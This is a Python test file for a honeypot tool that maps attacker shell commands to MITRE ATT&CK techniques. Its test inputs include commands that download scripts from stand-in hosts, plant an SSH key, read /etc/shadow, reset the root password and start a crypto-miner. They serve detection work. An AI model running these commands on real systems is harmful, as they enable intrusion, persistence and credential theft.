from honeyscope.mitre_rules import analyze_command, normalize


def techs(cmd):
    return set(analyze_command(cmd)["mitre_techniques"])


def test_core_mappings():
    assert "T1105" in techs("cd /tmp; wget http://x.test/a.sh")
    assert "T1098.004" in techs("echo 'ssh-rsa AAAA bot' >> ~/.ssh/authorized_keys")
    assert "T1003.008" in techs("cat /etc/shadow") and "T1087.001" in techs("cat /etc/passwd")
    assert "T1098" in techs("passwd root") and "T1110.002" not in techs("passwd root")
    assert "T1496" in techs("./x --donate-level 1 -o stratum+tcp://pool:3333")


def test_commands_are_matched_by_position_not_substring():
    assert "T1105" not in techs("echo this curl is a word")
    assert "T1033" not in techs("echo who am i")      # 'who' only counts as a command
    assert techs("") == set()


def test_baseline_shell_technique():
    assert techs("foobar --baz") == {"T1059.004"}


def test_normalize_collapses_volatile_parts():
    a = normalize("wget http://203.0.113.5:8080/x -O /tmp/abc123; chmod 777 /tmp/abc123")
    b = normalize("wget http://198.51.100.9/y -O /tmp/zzz999; chmod 777 /tmp/zzz999")
    assert a == b and "<URL>" in a
